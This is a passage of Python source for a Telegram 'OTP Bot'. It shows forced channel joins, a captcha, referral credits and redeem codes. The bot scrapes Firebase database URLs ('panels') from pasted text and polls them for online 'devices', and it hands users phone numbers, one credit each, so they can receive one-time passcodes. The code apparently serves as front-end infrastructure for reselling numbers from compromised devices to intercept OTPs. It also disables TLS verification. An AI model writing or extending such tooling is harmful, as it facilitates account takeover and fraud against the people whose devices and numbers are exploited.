                text=f"𝗝𝗢𝗜𝗡 {c.get('label','CHANNEL')[:25]}", url=c["url"])
        rows.append([btn])
    try:
        check_btn = InlineKeyboardButton(
            text="✅ 𝗖𝗛𝗘𝗖𝗞 𝗠𝗘𝗠𝗕𝗘𝗥𝗦𝗛𝗜𝗣",
            callback_data="force_verify",
            api_kwargs={"style": "success"})
    except TypeError:
        check_btn = InlineKeyboardButton(
            text="✅ 𝗖𝗛𝗘𝗖𝗞 𝗠𝗘𝗠𝗕𝗘𝗥𝗦𝗛𝗜𝗣", callback_data="force_verify")
    rows.append([check_btn])
    return InlineKeyboardMarkup(rows)


def _force_join_kb():
    rows = []
    for channel in REQUIRED_CHANNELS:
        if channel.get("url"):
            try:
                rows.append([InlineKeyboardButton(
                    f"🔗 𝗝𝗢𝗜𝗡 {channel['label']}",
                    url=channel["url"],
                    api_kwargs={"style": "primary"})])
            except TypeError:
                rows.append([InlineKeyboardButton(
                    f"🔗 𝗝𝗢𝗜𝗡 {channel['label']}", url=channel["url"])])
    rows.append([styled_button("✅ 𝗩𝗘𝗥𝗜𝗙𝗬 𝗝𝗢𝗜𝗡", "force_verify", "success")])
    return InlineKeyboardMarkup(rows)


def build_forcejoin_caption(first_name: str = "User") -> str:
    return (
        "🔗 𝗖𝗛𝗔𝗡𝗡𝗘𝗟 𝗝𝗢𝗜𝗡 𝗥𝗘𝗤𝗨𝗜𝗥𝗘𝗗\n\n"
        f"👋 Hi {first_name}!\n\n"
        "Join all channels below, then tap\n"
        "✅ 𝗖𝗛𝗘𝗖𝗞 𝗠𝗘𝗠𝗕𝗘𝗥𝗦𝗛𝗜𝗣"
    )


def build_welcome_caption_joined(first_name: str, user_id: int) -> str:
    safe_name = (first_name or 'User').strip()
    refer_link = f"https://t.me/{BOT_USERNAME}?start=ref_{user_id}"

    if user_id in ADMIN_IDS:
        remaining = "Unlimited ♾️"
    else:
        remaining = format_remaining_time(user_id)

    rec = _ensure_user_record(user_id)
    ref_count = rec.get("referral_count", 0)

    return (
        f"🌸 𝗛𝗶𝗶 {safe_name} ⚡\n\n"
        "🚀 𝗪𝗲𝗹𝗰𝗼𝗺𝗲 𝘁𝗼 𝗢𝗧𝗣 𝗕𝗼𝘁 ✴️\n\n"
        f"💎 𝗖𝗥𝗘𝗗𝗜𝗧𝗦 : {remaining}\n"
        "⚡ 𝟭 𝗡𝗨𝗠𝗕𝗘𝗥 = 𝟭 𝗖𝗥𝗘𝗗𝗜𝗧\n\n"
        f"🔗 𝗬𝗢𝗨𝗥 𝗥𝗘𝗙𝗘𝗥𝗥𝗔𝗟 𝗟𝗜𝗡𝗞 :\n<code>{refer_link}</code>\n\n"
        f"📊 𝗧𝗢𝗧𝗔𝗟 𝗥𝗘𝗙𝗘𝗥𝗥𝗔𝗟𝗦 : {ref_count}\n\n"
        f"🎁 𝟭 𝗥𝗘𝗙𝗘𝗥 = +{REFERRAL_CREDITS} 𝗖𝗥𝗘𝗗𝗜𝗧𝗦\n\n"
        "👇 𝗧𝗮𝗽 𝗯𝗲𝗹𝗼𝘄 𝘁𝗼 𝘀𝘁𝗮𝗿𝘁"
    )


# ============================================================
# CAPTCHA (INLINE + TEXT FALLBACK)
# ============================================================
def _new_math_captcha():
    a = random.randint(2, 15)
    b = random.randint(2, 15)
    op = random.choice(("+", "-", "×"))
    if op == "-" and a < b:
        a, b = b, a
    answer = a + b if op == "+" else a - b if op == "-" else a * b
    return f"{a} {op} {b}", answer


def captcha_inline_kb(answer: int):
    options = {answer}
    while len(options) < 4:
        offset = random.choice([-4, -3, -2, -1, 1, 2, 3, 4, 10])
        opt = answer + offset
        if opt >= 0:
            options.add(opt)
    shuffled = list(options)
    random.shuffle(shuffled)

    row = [
        InlineKeyboardButton(str(opt), callback_data=f"captcha_ans:{opt}:{answer}")
        for opt in shuffled
    ]
    return InlineKeyboardMarkup([row])


async def _send_captcha_prompt(context: ContextTypes.DEFAULT_TYPE, chat_id: int,
                               uid: int, *, edit_query=None):
    question, answer = _new_math_captcha()
    context.user_data["force_join_captcha"] = answer
    captcha_text = _bold_blockquote(
        f"🔐 𝗩𝗘𝗥𝗜𝗙𝗬 𝗖𝗔𝗣𝗧𝗖𝗛𝗔\n\n"
        f"🧮 Solve: {question} = ?\n\n"
        f"👇 𝗧𝗮𝗽 𝘁𝗵𝗲 𝗿𝗶𝗴𝗵𝘁 𝗮𝗻𝘀𝘄𝗲𝗿 𝗯𝗲𝗹𝗼𝘄"
    )
    kb = captcha_inline_kb(answer)
    if edit_query is not None:
        ok = await _safe_edit_callback_message(
            edit_query, captcha_text, parse_mode="HTML", reply_markup=kb
        )
        if ok:
            return
    await context.bot.send_message(
        chat_id=chat_id, text=captcha_text, parse_mode="HTML", reply_markup=kb
    )


# ============================================================
# SEND WELCOME
# ============================================================
async def send_welcome_photo(chat_id: int, first_name: str, *,
                              user_id: int = 0,
                              show_force_join: bool,
                              reply_markup=None, bot=None):
    try:
        caption = (build_forcejoin_caption(first_name)
                   if show_force_join
                   else build_welcome_caption_joined(first_name, user_id))
        payload = {
            "chat_id": chat_id,
            "photo": WELCOME_IMAGE_URL,
            "caption": _bold_blockquote(caption),
            "parse_mode": "HTML",
        }
        if reply_markup is not None:
            payload["reply_markup"] = (
                reply_markup.to_dict() if hasattr(reply_markup, "to_dict") else reply_markup
            )
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
        async with aiohttp.ClientSession() as session:
            async with session.post(url, json=payload,
                                     timeout=aiohttp.ClientTimeout(total=15)) as resp:
                data = await resp.json()
                if data.get("ok"):
                    return
                if bot:
                    await bot.send_message(
                        chat_id=chat_id, text=_bold_blockquote(caption),
                        parse_mode="HTML", reply_markup=reply_markup)
    except Exception as e:
        logger.error(f"[WELCOME] error: {e}")


# ============================================================
# ACCESS MIDDLEWARE
# ============================================================
async def _require_access(update: Update, context: ContextTypes.DEFAULT_TYPE,
                          *, edit_target=None):
    user = update.effective_user
    uid = user.id

    if uid in banned_users and uid not in ADMIN_IDS:
        if update.effective_message:
            try:
                await update.effective_message.reply_text("🚫 You are banned from using this bot.")
            except Exception:
                pass
        return False

    # 1) Maintenance
    if maintenance_mode and uid not in ADMIN_IDS:
        maintenance_text = _bold_blockquote("🛠️ 𝗕𝗢𝗧 𝗠𝗔𝗜𝗡𝗧𝗘𝗡𝗔𝗡𝗖𝗘 𝗠𝗢𝗗𝗘 𝗢𝗡 ⚙️")
        if edit_target is not None and update.callback_query:
            await _safe_edit_callback_message(
                update.callback_query, maintenance_text, parse_mode="HTML"
            )
        elif update.effective_message:
            try:
                await update.effective_message.reply_text(
                    maintenance_text, parse_mode="HTML")
            except Exception:
                pass
        return False

    # 2) Force Join
    if REQUIRED_CHANNELS and uid not in ADMIN_IDS:
        joined = await check_force_join(context.bot, uid)
        user_access_state[uid] = joined
        if not joined:
            verified_access_users.discard(uid)
            context.user_data.pop("force_join_captcha", None)
            context.user_data.pop("force_join_verified", None)
            unjoined = await get_unjoined_channels(context.bot, uid)
            kb = build_dynamic_force_join_keyboard(unjoined)
            caption = build_forcejoin_caption(user.first_name or 'User')
            if edit_target is not None and update.callback_query:
                ok = await _safe_edit_callback_message(
                    update.callback_query, _bold_blockquote(caption),
                    parse_mode="HTML", reply_markup=kb
                )
                if ok:
                    return False
            chat_id = (update.effective_chat.id if update.effective_chat
                       else update.callback_query.message.chat_id)
            await send_welcome_photo(
                chat_id=chat_id, first_name=user.first_name or 'User',
                user_id=uid, show_force_join=True,
                reply_markup=kb, bot=context.bot)
            return False

    # 3) Captcha
    if (captcha_enabled and uid not in ADMIN_IDS
            and uid not in verified_access_users
            and not context.user_data.get("force_join_verified")):
        chat_id = (update.effective_chat.id if update.effective_chat
                   else update.callback_query.message.chat_id)
        await _send_captcha_prompt(
            context, chat_id, uid,
            edit_query=(update.callback_query if edit_target is not None else None)
        )
        return False

    # 4) Access Time Check
    if uid not in ADMIN_IDS and not has_access(uid):
        access_msg = _bold_blockquote(
            "⚠️ 𝗜𝗡𝗦𝗨𝗙𝗙𝗜𝗖𝗜𝗘𝗡𝗧 𝗖𝗥𝗘𝗗𝗜𝗧𝗦\n\n"
            "💎 𝗬𝗼𝘂𝗿 𝗰𝗿𝗲𝗱𝗶𝘁 𝗯𝗮𝗹𝗮𝗻𝗰𝗲 𝗶𝘀 𝟬.\n"
            "🎟️ Use /redeem CODE or refer friends!\n\n"
            f"🎁 𝟭 𝗥𝗘𝗙𝗘𝗥 = +{REFERRAL_CREDITS} 𝗖𝗥𝗘𝗗𝗜𝗧𝗦\n\n"
            "🔗 𝗬𝗢𝗨𝗥 𝗥𝗘𝗙𝗘𝗥𝗥𝗔𝗟 𝗟𝗜𝗡𝗞 :\n"
            f"<code>https://t.me/{BOT_USERNAME}?start=ref_{uid}</code>\n\n"
            "📌 𝗦𝗵𝗮𝗿𝗲 𝘁𝗵𝗶𝘀 𝗹𝗶𝗻𝗸 𝘄𝗶𝘁𝗵 𝗳𝗿𝗶𝗲𝗻𝗱𝘀 𝘁𝗼 𝗴𝗲𝘁 𝗮𝗰𝗰𝗲𝘀𝘀!")
        if edit_target is not None and update.callback_query:
            ok = await _safe_edit_callback_message(
                update.callback_query, access_msg, parse_mode="HTML"
            )
            if ok:
                return False
        if update.effective_message:
            try:
                await update.effective_message.reply_text(
                    access_msg, parse_mode="HTML")
            except Exception:
                pass
        return False

    return True


# ============================================================
# FORCE VERIFY CALLBACK
# ============================================================
async def force_verify_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    uid = q.from_user.id
    first_name = q.from_user.first_name or 'User'

    if maintenance_mode and uid not in ADMIN_IDS:
        await _safe_edit_callback_message(
            q, _bold_blockquote("🛠️ 𝗠𝗔𝗜𝗡𝗧𝗘𝗡𝗔𝗡𝗖𝗘 𝗠𝗢𝗗𝗘 𝗢𝗡"), parse_mode="HTML"
        )
        return

    joined = await check_force_join(context.bot, uid)
    user_access_state[uid] = joined

    if joined:
        verified_access_users.discard(uid)
        context.user_data.pop("force_join_captcha", None)
        context.user_data.pop("force_join_verified", None)
        try:
            await q.message.delete()
        except Exception:
            pass

        if captcha_enabled and uid not in ADMIN_IDS:
            await _send_captcha_prompt(context, q.message.chat_id, uid)
        else:
            await _send_main_menu(context, q.message.chat_id, first_name, uid)
    else:
        verified_access_users.discard(uid)
        context.user_data.pop("force_join_captcha", None)
        unjoined = await get_unjoined_channels(context.bot, uid)
        try:
            await q.answer("❌ Join all channels first!", show_alert=True)
        except Exception:
            pass
        kb = build_dynamic_force_join_keyboard(unjoined)
        try:
            await q.message.delete()
        except Exception:
            pass
        await send_welcome_photo(
            chat_id=q.message.chat_id, first_name=first_name,
            user_id=uid, show_force_join=True,
            reply_markup=kb, bot=context.bot)


# ============================================================
# MAIN MENU
# ============================================================
def connect_inline_kb():
    return InlineKeyboardMarkup([
        [styled_button("🎲 𝗚𝗘𝗡𝗘𝗥𝗔𝗧𝗘 𝗡𝗨𝗠𝗕𝗘𝗥", "generate_number", "success")],
        [
            styled_button("👤 MY ACCOUNT", "user_my_account", "primary"),
            styled_button("🎟️ REDEEM CODE", "user_redeem_prompt", "primary"),
        ],
        [styled_button("🏆 TOP REFERRERS", "user_leaderboard", "primary")],
    ])


async def _send_main_menu(context, chat_id: int, first_name: str, uid: int):
    kb = connect_inline_kb()
    try:
        await context.bot.send_photo(
            chat_id=chat_id,
            photo=WELCOME_IMAGE_URL,
            caption=_bold_blockquote(build_welcome_caption_joined(first_name, uid)),
            parse_mode="HTML",
            reply_markup=kb,
        )
    except Exception as exc:
        logger.info("welcome photo fallback to text: %s", type(exc).__name__)
        await context.bot.send_message(
            chat_id=chat_id,
            text=_bold_blockquote(build_welcome_caption_joined(first_name, uid)),
            parse_mode="HTML",
            reply_markup=kb,
        )


# ============================================================
# STYLING HELPERS
# ============================================================
def _bold_blockquote(text: str) -> str:
    if str(text).lstrip().startswith("<blockquote>"):
        return str(text)
    raw = str(text)

    def convert_plain(value: str) -> str:
        converted = []
        for char in value.replace("*", ""):
            code = ord(char)
            if "A" <= char <= "Z":
                converted.append(chr(0x1D5D4 + (code - ord("A"))))
            elif "a" <= char <= "z":
                converted.append(chr(0x1D5EE + (code - ord("a"))))
            elif "0" <= char <= "9":
                converted.append(chr(0x1D7EC + (code - ord("0"))))
            else:
                converted.append(char)
        return html_escape("".join(converted), quote=False)

    pieces = []
    cursor = 0
    pattern = re.compile(
        r"(?P<html_code><code>(?P<html_inner>.*?)</code>)|(?P<bt>`(?P<bt_inner>[^`]+)`)",
        re.DOTALL | re.IGNORECASE,
    )
    for match in pattern.finditer(raw):
        pieces.append(convert_plain(raw[cursor:match.start()]))
        if match.group("html_code"):
            inner = match.group("html_inner")
            pieces.append(f"<code>{html_escape(inner, quote=False)}</code>")
        else:
            pieces.append(f"<code>{html_escape(match.group('bt_inner'), quote=False)}</code>")
        cursor = match.end()
    pieces.append(convert_plain(raw[cursor:]))
    return f"<blockquote>{''.join(pieces)}</blockquote>"


def styled_button(text: str, callback_data: str, style: str = None,
                  icon_custom_emoji_id: str = None):
    kwargs = {"callback_data": callback_data}
    if style:
        kwargs["api_kwargs"] = {"style": style}
        if icon_custom_emoji_id:
            kwargs["api_kwargs"]["icon_custom_emoji_id"] = icon_custom_emoji_id
    try:
        return InlineKeyboardButton(text, **kwargs)
    except TypeError:
        return InlineKeyboardButton(text, callback_data=callback_data)


# ============================================================
# TIME FORMATTER
# ============================================================
def _format_time(ts_key) -> str:
    if not ts_key:
        return "Unknown"
    try:
        s = str(ts_key).strip()
        if re.fullmatch(r"\d+", s):
            n = int(s)
            if n > 10**12:
                n = n // 1000
            elif n < 10**9:
                return s
            dt = datetime.fromtimestamp(n)
            return dt.strftime("%d-%m-%Y | %I:%M:%S %p")
        return s
    except Exception:
        return str(ts_key)



# ============================================================
# SINGLE DATA STORE, BAN/REVOKE, URL PARSER & SHARED SESSION
# ============================================================
BANNED_USERS_FILE = os.getenv("BANNED_USERS_FILE", "banned_users.json")
banned_users: Set[int] = set()
dead_fb_tags: Set[str] = set()
_shared_http_session: Optional[aiohttp.ClientSession] = None

def _load_banned_users() -> Set[int]:
    try:
        with open(BANNED_USERS_FILE, "r", encoding="utf-8") as fh:
            vals = json.load(fh)
        if isinstance(vals, list):
            return {int(v) for v in vals}
    except Exception:
        pass
    return set()

_last_disk_save_ts: float = 0.0

def _save_all_data_single_file(force: bool = False):
    global _last_disk_save_ts
    now_s = time.monotonic()
    if not force and (now_s - _last_disk_save_ts) < 10.0:
        return
    _last_disk_save_ts = now_s
    try:
        bundle = {
            "saved_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            "users": sorted(known_users),
            "banned_users": sorted(banned_users),
            "firebases": [{"url": u, "tag": t} for u, t in global_fb_list],
            "referrals": REFERRAL_DB,
            "redeem_codes": REDEEM_CODES_DB,
            "channels": REQUIRED_CHANNELS,
            "maintenance_mode": maintenance_mode,
            "captcha_enabled": captcha_enabled,
            "welcome_image": WELCOME_IMAGE_URL,
            "seen_numbers": sorted(list(seen_numbers_registry))[:5000],
        }
        tmp = f"{ALL_DATA_FILE}.tmp"
        with open(tmp, "w", encoding="utf-8") as fh:
            json.dump(bundle, fh, ensure_ascii=False, separators=(",", ":"))
        if os.path.exists(ALL_DATA_FILE):
            try:
                import shutil as _sh
                _sh.copy2(ALL_DATA_FILE, f"{ALL_DATA_FILE}.bak")
            except Exception:
                pass
        os.replace(tmp, ALL_DATA_FILE)
    except Exception as exc:
        logger.warning("single file save failed: %s", exc)

def _load_all_data_single_file():
    global banned_users, global_fb_list, REQUIRED_CHANNELS, maintenance_mode, captcha_enabled, WELCOME_IMAGE_URL
    banned_users = _load_banned_users()
    try:
        bundle = None
        bak_path = f"{ALL_DATA_FILE}.bak"
        for candidate_path in (ALL_DATA_FILE, bak_path):
            if not os.path.exists(candidate_path):
                continue
            try:
                with open(candidate_path, "r", encoding="utf-8") as fh:
                    parsed = json.load(fh)
                if isinstance(parsed, dict):
                    bundle = parsed
                    if candidate_path == bak_path:
                        import shutil as _sh
                        _sh.copy2(bak_path, ALL_DATA_FILE)
                        logger.warning("Recovered corrupt %s from backup", ALL_DATA_FILE)
                    break
            except Exception:
                continue
        if isinstance(bundle, dict):
            if isinstance(bundle.get("banned_users"), list):
                banned_users.update(int(x) for x in bundle["banned_users"])
            if isinstance(bundle.get("users"), list):
                known_users.update(int(x) for x in bundle["users"])
            if isinstance(bundle.get("firebases"), list) and not global_fb_list:
                for i, item in enumerate(bundle["firebases"]):
                    if isinstance(item, dict) and item.get("url"):
                        nu = normalize_fb_url(str(item["url"]))
                        if nu:
                            global_fb_list.append((nu, f"FB{len(global_fb_list) + 1}"))
            if isinstance(bundle.get("referrals"), dict) and not REFERRAL_DB:
                REFERRAL_DB.update(bundle["referrals"])
            if isinstance(bundle.get("redeem_codes"), dict):
                REDEEM_CODES_DB.update(bundle["redeem_codes"])
            if isinstance(bundle.get("channels"), list) and bundle["channels"]:
                REQUIRED_CHANNELS = [c for c in bundle["channels"] if isinstance(c, dict) and c.get("id")]
            if "maintenance_mode" in bundle:
                maintenance_mode = bool(bundle["maintenance_mode"])
            if "captcha_enabled" in bundle:
                captcha_enabled = bool(bundle["captcha_enabled"])
            if bundle.get("welcome_image"):
                WELCOME_IMAGE_URL = str(bundle["welcome_image"]).strip()
            if isinstance(bundle.get("seen_numbers"), list):
                seen_numbers_registry.update(str(x).strip() for x in bundle["seen_numbers"] if str(x).strip())
    except Exception:
        pass

_load_all_data_single_file()

async def get_shared_session() -> aiohttp.ClientSession:
    global _shared_http_session
    if _shared_http_session is None or _shared_http_session.closed:
        conn = aiohttp.TCPConnector(limit=8, limit_per_host=2, ttl_dns_cache=300, ssl=False)
        _shared_http_session = aiohttp.ClientSession(
            connector=conn,
            timeout=aiohttp.ClientTimeout(total=2.2, connect=1.2),
        )
    return _shared_http_session

async def close_shared_session():
    global _shared_http_session
    if _shared_http_session and not _shared_http_session.closed:
        try:
            await _shared_http_session.close()
        except Exception:
            pass
    _shared_http_session = None

def extract_firebase_urls_any_format(raw_text: str) -> List[str]:
    if not raw_text:
        return []
    found: List[str] = []
    seen = set()

    # Join spaced dots/hyphens/slashes/colons
    s = re.sub(r"\s*\.\s*", ".", str(raw_text))
    s = re.sub(r"\s*-\s*", "-", s)
    s = re.sub(r"\s*/\s*", "/", s)
    s = re.sub(r"\s*:\s*", ":", s)

    # Collapse spaces inside hostnames ending in .com (e.g. "foo - bar . firebaseio . com")
    def _clean_host(m):
        return re.sub(r"\s+", "", m.group(0))

    s = re.sub(
        r"(?:https?://)?[A-Za-z0-9_.\-\s]{2,150}\.com(?:[A-Za-z0-9_./\-\s]{0,80})?",
        _clean_host,
        s,
        flags=re.IGNORECASE,
    )

    matches = re.findall(
        r"(?:https?://)?[A-Za-z0-9.-]+\.(?:firebaseio\.com|firebasedatabase\.app)(?:/[A-Za-z0-9_.-]*)*",
        s,
        flags=re.IGNORECASE,
    )
    for m in matches:
        u = m.strip().rstrip("\"',;)]}>.")
        if not u:
            continue
        if not u.lower().startswith(("http://", "https://")):
            u = "https://" + u
        if u.lower().endswith(".com") and ("firebaseio" not in u.lower() and "firebasedatabase" not in u.lower()):
            # Only keep if it looks like a firebaseio/firebasedatabase host
            continue
        norm = normalize_fb_url(u)
        if norm and norm not in seen:
            seen.add(norm)
            found.append(norm)
    return found

async def _safe_send_flood(bot, chat_id: int, text: str, parse_mode: Optional[str] = None):
    while True:
        try:
            await bot.send_message(chat_id=chat_id, text=text, parse_mode=parse_mode)
            return True
        except RetryAfter as exc:
            await asyncio.sleep(float(getattr(exc, "retry_after", 2)) + 0.5)
        except Exception:
            return False


# ============================================================
# UPGRADES: MY ACCOUNT (/me), LEADERBOARD, STAGGERED REFRESH,
# UNBAN & JSON BACKUP RESTORE
# ============================================================
def _build_my_account_text(uid: int, first_name: str = "User") -> str:
    rec = _ensure_user_record(uid)
    rem = format_remaining_time(uid)
    ref_cnt = int(rec.get("referral_count", len(rec.get("referrals", []))) or 0)
    link = f"https://t.me/{BOT_USERNAME}?start=ref_{uid}"
    return (
        f"👤 <b>MY ACCOUNT</b>\n\n"
        f"👋 User: {html_escape(first_name or 'User')} (<code>{uid}</code>)\n"
        f"💎 Balance: <b>{html_escape(rem)}</b>\n"
        f"⚡ Cost: <b>1 Number = 1 Credit</b>\n"
        f"👥 Total Referrals: <b>{ref_cnt}</b>\n"
        f"🎁 Rule: 1 Refer = +{REFERRAL_CREDITS} Credits\n\n"
        f"🔗 Referral Link:\n<code>{html_escape(link)}</code>"
    )

def _build_leaderboard_text() -> str:
    ranked = []
    for uid_str, rec in (REFERRAL_DB or {}).items():
        if not isinstance(rec, dict):
            continue
        cnt = int(rec.get("referral_count", len(rec.get("referrals", []))) or 0)
        if cnt > 0:
            ranked.append((cnt, uid_str))
    ranked.sort(key=lambda x: x[0], reverse=True)
    if not ranked:
        return "🏆 <b>TOP REFERRERS</b>\n\nAbhi koi valid referral record nahi hai."
    medals = {1: "🥇", 2: "🥈", 3: "🥉"}
    lines = ["🏆 <b>TOP 10 REFERRERS</b>\n"]
    for idx, (cnt, uid_str) in enumerate(ranked[:10], 1):
        badge = medals.get(idx, f"#{idx}")
        lines.append(f"{badge} User <code>{html_escape(uid_str)}</code> — <b>{cnt}</b> referrals")
    return "\n".join(lines)


async def redeem_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if not user:
        return
    if user.id not in known_users:
        known_users.add(user.id)
        _save_user_ids()
    _ensure_user_record(user.id)
    args = context.args if context.args else []
    if not args:
        context.user_data["awaiting_redeem"] = True
        await update.effective_message.reply_text(
            "🎟️ <b>REDEEM CODE</b>\n\nApna redeem code bhejein (e.g. <code>VIP5</code>):",
            parse_mode="HTML",
        )
        return
    ok, msg = claim_redeem_code(user.id, args[0])
    await update.effective_message.reply_text(msg, parse_mode="HTML", reply_markup=connect_inline_kb())

async def me_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if not user:
        return
    if not await _require_access(update, context):
        return
    kb = InlineKeyboardMarkup([
        [styled_button("🏆 TOP REFERRERS", "user_leaderboard", "primary")],
        [styled_button("🎲 GENERATE NUMBER", "generate_number", "success")],
    ])
    await update.effective_message.reply_text(
        _build_my_account_text(user.id, user.first_name or 'User'),
        parse_mode="HTML",
        reply_markup=kb,
    )

async def topref_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.effective_user:
        return
    await update.effective_message.reply_text(
        _build_leaderboard_text(),
        parse_mode="HTML",
    )

async def _refresh_staggered_batch(fb_subset: List[tuple], batch_size: int = 2):
    merged_devs = {}
    tot_on = tot_off = tot_fr = tot_ol = 0
    per_fb_all = {}
    for i in range(0, len(fb_subset), max(1, batch_size)):
        chunk = fb_subset[i:i + batch_size]
        devs_part = await fetch_devices_all_firebases(chunk, only_online=True, max_per_fb=5)
        on_c, off_c, fr_c, ol_c, per_fb_part = await fetch_counts_all_firebases(chunk)
        if isinstance(devs_part, dict):
            merged_devs.update(devs_part)
        tot_on += int(on_c or 0)
        tot_off += int(off_c or 0)
        tot_fr += int(fr_c or 0)
        tot_ol += int(ol_c or 0)
        if isinstance(per_fb_part, dict):
            per_fb_all.update(per_fb_part)
        if i + batch_size < len(fb_subset):
            gc.collect()
            await asyncio.sleep(0.8)
    return merged_devs, tot_on, tot_off, tot_fr, tot_ol, per_fb_all

def restore_from_json_payload(payload: dict) -> dict:
    global global_fb_list, REQUIRED_CHANNELS, maintenance_mode, captcha_enabled, REFERRAL_DB
    if not isinstance(payload, dict):
        raise ValueError("Invalid JSON root")
    restored = {"firebases": 0, "users": 0, "banned": 0, "referrals": 0}
    if isinstance(payload.get("firebases"), list):
        new_fbs = []
        seen_u = set()
        for idx, item in enumerate(payload["firebases"]):
            if isinstance(item, dict) and item.get("url"):
                nu = normalize_fb_url(str(item["url"]))
                if nu and nu not in seen_u:
                    seen_u.add(nu)
                    new_fbs.append((nu, f"FB{len(new_fbs) + 1}"))
        if new_fbs:
            global_fb_list = new_fbs
            restored["firebases"] = len(global_fb_list)
    if isinstance(payload.get("users"), list):
        for u in payload["users"]:
            try:
                known_users.add(int(u))
                restored["users"] += 1
            except Exception:
                pass
    if isinstance(payload.get("banned_users"), list):
        banned_users.clear()
        for b in payload["banned_users"]:
            try:
                banned_users.add(int(b))
                restored["banned"] += 1
            except Exception:
                pass
    if isinstance(payload.get("referrals"), dict):
        REFERRAL_DB.update(payload["referrals"])
        restored["referrals"] = len(payload["referrals"])
    if isinstance(payload.get("channels"), list):
        REQUIRED_CHANNELS = [c for c in payload["channels"] if isinstance(c, dict) and c.get("id")]
    if "maintenance_mode" in payload:
        maintenance_mode = bool(payload["maintenance_mode"])
    if "captcha_enabled" in payload:
        captcha_enabled = bool(payload["captcha_enabled"])
    if isinstance(payload.get("seen_numbers"), list):
        seen_numbers_registry.update(str(x).strip() for x in payload["seen_numbers"] if str(x).strip())
    _save_all_data_single_file()
    return restored


# ============================================================
# ADMIN SET WELCOME IMAGE (PHOTO FILE_ID OR DIRECT URL)
# ============================================================
WELCOME_IMAGE_FILE = os.getenv("WELCOME_IMAGE_FILE", "welcome_image.json")

def _load_saved_welcome_image() -> str:
    try:
        with open(WELCOME_IMAGE_FILE, "r", encoding="utf-8") as fh:
            data = json.load(fh)
        if isinstance(data, dict) and data.get("value"):
            return str(data["value"]).strip()
    except Exception:
        pass
    return WELCOME_IMAGE_URL

def _save_welcome_image(val: str):
    global WELCOME_IMAGE_URL
    WELCOME_IMAGE_URL = str(val).strip()
    _save_all_data_single_file()

WELCOME_IMAGE_URL = _load_saved_welcome_image()

async def admin_photo_welcome_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if not user or user.id not in ADMIN_IDS:
        return
    if context.user_data.get("admin_action") != "set_welcome_img":
        return
    photos = update.message.photo if update.message else None
    if not photos:
        return
    best_photo = photos[-1]
    _save_welcome_image(best_photo.file_id)
    context.user_data.pop("admin_action", None)
    await update.message.reply_text(
        "✅ *Welcome Image Updated (Photo)*\n\nAb `/start` par yahi photo dikhegi.",
        parse_mode="Markdown",
        reply_markup=admin_panel_kb(),
    )


# ============================================================
# LIVE SYSTEM & CACHE HEALTH (/health) + ANTI-SPAM COOLDOWN
# ============================================================
BOT_START_TIME = time.monotonic()
ACTION_COOLDOWN_SEC = 2.5
_last_user_action_ts: Dict[int, float] = {}

def _check_and_set_cooldown(uid: int, cooldown: float = ACTION_COOLDOWN_SEC) -> float:
    if uid in ADMIN_IDS:
        return 0.0
    now = time.monotonic()
    prev = _last_user_action_ts.get(uid, 0.0)
    rem = cooldown - (now - prev)
    if rem > 0:
        return round(rem, 1)
    _last_user_action_ts[uid] = now
    return 0.0

def _get_ram_usage_mb() -> float:
    try:
        if os.path.exists("/proc/self/status"):
            with open("/proc/self/status", "r", encoding="utf-8", errors="ignore") as fh:
                for line in fh:
                    if line.startswith("VmRSS:"):
                        kb = float(line.split()[1])
                        return round(kb / 1024.0, 2)
    except Exception:
        pass
    try:
        import resource
        rss_kb = float(resource.getrusage(resource.RUSAGE_SELF).ru_maxrss)
        if os.uname().sysname.lower() == "darwin":
            return round(rss_kb / (1024.0 * 1024.0), 2)
        return round(rss_kb / 1024.0, 2)
    except Exception:
        return 0.0

def _format_uptime() -> str:
    sec = max(0, int(time.monotonic() - BOT_START_TIME))
    hrs, rem = divmod(sec, 3600)
    mins, secs = divmod(rem, 60)
    if hrs > 0:
        return f"{hrs}h {mins}m {secs}s"
    if mins > 0:
        return f"{mins}m {secs}s"
    return f"{secs}s"

def _build_system_health_text() -> str:
    ram_mb = _get_ram_usage_mb()
    uptime_str = _format_uptime()
    cached_devs = len(global_device_cache.get("devices") or {})
    last_upd = global_device_cache.get("updated_at") or "Not loaded yet"
    next_ref = _seconds_until_next_refresh()
    n_m, n_s = divmod(next_ref, 60)
    return (
        "📊 <b>LIVE SYSTEM & CACHE HEALTH</b>\n\n"
        f"🧠 RAM Usage: <b>{ram_mb} MB</b>\n"
        f"⏱️ Uptime: <b>{html_escape(uptime_str)}</b>\n"
        f"📱 Cached Devices: <b>{cached_devs}</b>\n"
        f"🔥 Active Panels: <b>{len(global_fb_list)}</b>\n"
        f"🕒 Last Refresh: <code>{html_escape(str(last_upd))}</code>\n"
        f"⏳ Next Refresh: <b>{n_m}:{n_s:02d}</b>"
    )

async def health_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.effective_user:
        return
    await update.effective_message.reply_text(
        _build_system_health_text(),
        parse_mode="HTML",
        reply_markup=admin_back_kb() if update.effective_user.id in ADMIN_IDS else None,
    )


# ============================================================
# AUTO-BACKUP + CRASH / HIGH-RAM ALERT TO ADMIN (7275943377)
# ============================================================
HIGH_RAM_ALERT_MB = 130.0
ALERT_COOLDOWN_SEC = 900.0
_last_ram_alert_ts: float = 0.0
_last_auto_backup_ts: float = 0.0
CRASH_FLAG_FILE = os.getenv("CRASH_FLAG_FILE", "last_crash_alert.json")

async def send_admin_alert_and_backup(bot_obj, reason: str, include_backup: bool = True):
    global _last_auto_backup_ts
    target_bot = bot_obj or bot_instance
    if not target_bot:
        return
    now = time.monotonic()
    ram_mb = _get_ram_usage_mb() if "_get_ram_usage_mb" in globals() else 0.0
    msg = (
        f"⚠️ <b>BOT ALERT</b>\n"
        f"• Reason: <code>{html_escape(str(reason)[:200])}</code>\n"
        f"• RAM: <b>{ram_mb} MB</b>\n"
        f"• Panels: <b>{len(global_fb_list)}</b> | Users: <b>{len(known_users)}</b>"
    )
    for aid in ADMIN_IDS:
        try:
            await target_bot.send_message(chat_id=aid, text=msg, parse_mode="HTML")
